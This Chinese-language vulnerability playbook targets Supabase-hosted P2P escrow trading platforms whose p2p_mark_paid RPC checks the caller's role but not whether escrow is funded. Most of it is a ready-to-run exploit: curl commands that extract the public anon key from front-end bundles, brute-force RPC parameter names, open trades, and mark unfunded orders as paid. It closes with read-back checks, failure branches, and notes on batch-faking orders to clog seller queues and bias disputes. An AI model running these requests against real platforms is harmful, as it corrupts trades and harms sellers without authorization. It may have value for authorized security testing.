# Supabase P2P 交易状态机缺失托管闸门（p2p_mark_paid 无付款事实校验）

## 适用面
Supabase（PostgREST `/rest/v1/rpc`）承载的 P2P / 担保交易平台。特征：状态推进类 RPC 只校验调用者角色（buyer/seller），
不校验该推进所依赖的业务前置条件（托管注资 escrow_funded / tx_hash / 支付凭证 / 金额）。

## 前置条件（缺一不可）
1. 从主站前端 bundle 取 Supabase 项目地址与 anon JWT（公开 key，可直接用）：
   ```bash
   curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
   curl -sk https://<FRONTEND_HOST>/assets/<chunk>.js \
     | grep -oE 'https://[a-z0-9]+\.supabase\.co|eyJhbGciOiJIUzI1NiIsInR5cCI6I[A-Za-z0-9._-]+'
   ```
2. 两个自助注册的普通账号（`user_roles.role=user`）：A = seller（持 sell 侧 offer），B = buyer。
3. 该 sell offer 的 `offer_id` / `method_id` / 面额区间——可匿名从 `/rest/v1/offers` 读取。

## 步骤 0：RPC 签名收敛（Supabase 通用手法）
PostgREST 对不存在的函数参数组合返回 `404 + code=PGRST202`。逐个单键试探：

```
_trade_id  trade_id  tradeId  _tradeId  trade  _trade  p_trade_id  p_id  _id  id
_trade_uuid  trade_uuid  uuid  _uuid  _t  t_id
```

只有 `_trade_id` 越过 PGRST202 ⇒ 真实签名 `p2p_mark_paid(_trade_id uuid)`。
（Supabase 默认无 introspection，逐键试探是最省成本的函数签名测绘。）

## 步骤 1：用 buyer 账号建出真实 trade（同族缺陷 p2p_open_trade）
```bash
curl -sS -k --noproxy '*' -X POST \
  "https://<REF>.supabase.co/rest/v1/rpc/p2p_open_trade" \
  -H "apikey: <ANON>" -H "Authorization: Bearer <BUYER_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"_crypto_amount":0.001,"_method_id":"<METHOD_ID>","_offer_id":"<OFFER_ID>","_price_usd":1.0}'
# → HTTP 200 "<TRADE_ID>"
```

## 步骤 2：基线（必须未注资才算命中面）
```bash
curl -sS -k --noproxy '*' \
  "https://<REF>.supabase.co/rest/v1/trades?select=status,escrow_funded,escrow_locked_at&id=eq.<TRADE_ID>" \
  -H "apikey: <ANON>" -H "Authorization: Bearer <SELLER_TOKEN>"
# → 200 [{"status":"pending_payment","escrow_funded":false,"escrow_locked_at":null}]
```

## 步骤 3【核心】buyer 一次 RPC 推进状态机
```bash
curl -sS -k --noproxy '*' -X POST \
  "https://<REF>.supabase.co/rest/v1/rpc/p2p_mark_paid" \
  -H "apikey: <ANON>" -H "Authorization: Bearer <BUYER_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"_trade_id":"<TRADE_ID>"}'
# → HTTP 204（空 body）
```

## 步骤 4：阴性对照（证明 204 不是无条件放行）
同一条请求换 seller token：
```
HTTP 400 {"code":"P0001","message":"Only the buyer can mark this trade as paid"}
```

## 步骤 5：读回坐实（判据看库内字段，不能只看 204）
```bash
curl -sS -k --noproxy '*' \
  "https://<REF>.supabase.co/rest/v1/trades?select=*&id=eq.<TRADE_ID>" \
  -H "apikey: <ANON>" -H "Authorization: Bearer <SELLER_TOKEN>"
```
漏洞成立时的字段：
| 字段 | 期望（成立） | 说明 |
|---|---|---|
| status | `paid` | 原 `pending_payment` |
| state | `PAYMENT_MARKED` | |
| payment_status | `BUYER_MARKED_PAID` | |
| paid_at / buyer_marked_paid_at | 有时间戳 | |
| escrow_funded | `false` | **未注资** |
| escrow_locked_at | `null` | |
| seller_confirmed_at / release_deadline_at | `null` | |

## 旁证：产品设计上「注资」先于「付款」
```bash
curl -sS -k --noproxy '*' \
  "https://<REF>.supabase.co/rest/v1/trade_messages?trade_id=eq.<TRADE_ID>" \
  -H "apikey: <ANON>" -H "Authorization: Bearer <TOKEN>"
```
系统消息原文：「Escrow is NOT funded yet… Do not pay until this chat confirms escrow is funded.」

## 失败分支 / 常见原因
- `404 PGRST202`：参数名猜错。注意 `_trade_id` 与 `trade_id` 都会 202，必须逐个试。
- `400 P0001 "Only the buyer can mark this trade as paid"`：token 用了 seller 的，换成 buyer。
- `204` 但读回 `status` 未变：写被 RLS 静默过滤或另有 trigger 拦截 —— 此时结论不成立，不要硬报。
- 基线 `escrow_funded=true`：订单已注资，绕过的是别的路径，重新取一笔未注资订单。

## 影响与限制
- 单条 RPC 即把未注资订单锁进「已付款」，此后 `p2p_cancel` 被永久拒绝
  （"buyer already marked this trade as paid"），卖家订单队列被污染，
  争议流程中出现对卖家不利的 `state=PAYMENT_MARKED` / `paid_at`。
- 与同族 `p2p_open_trade`（建单时不校验卖家托管）组合，可对任意 sell offer
  批量伪造「已付款待发货」订单，占用撮合位。
- 未直接换到卡号或资金：`submitCard` 在 `paid` 与 `pending_payment` 两态均返回
  "Submission is not available"，`gift_card_verifications` 对该 trade 为 0 行
  ⇒ 定级 medium，不是 critical。

## 证伪条件（任一成立则结论需重定）
(a) `p2p_mark_paid` 对 `escrow_funded=false` 返回 400「Escrow not funded」类错误；
(b) 读回 `status` 仍为 `pending_payment`；
(c) seller 调用同样返回 204（说明根本没有归属校验）。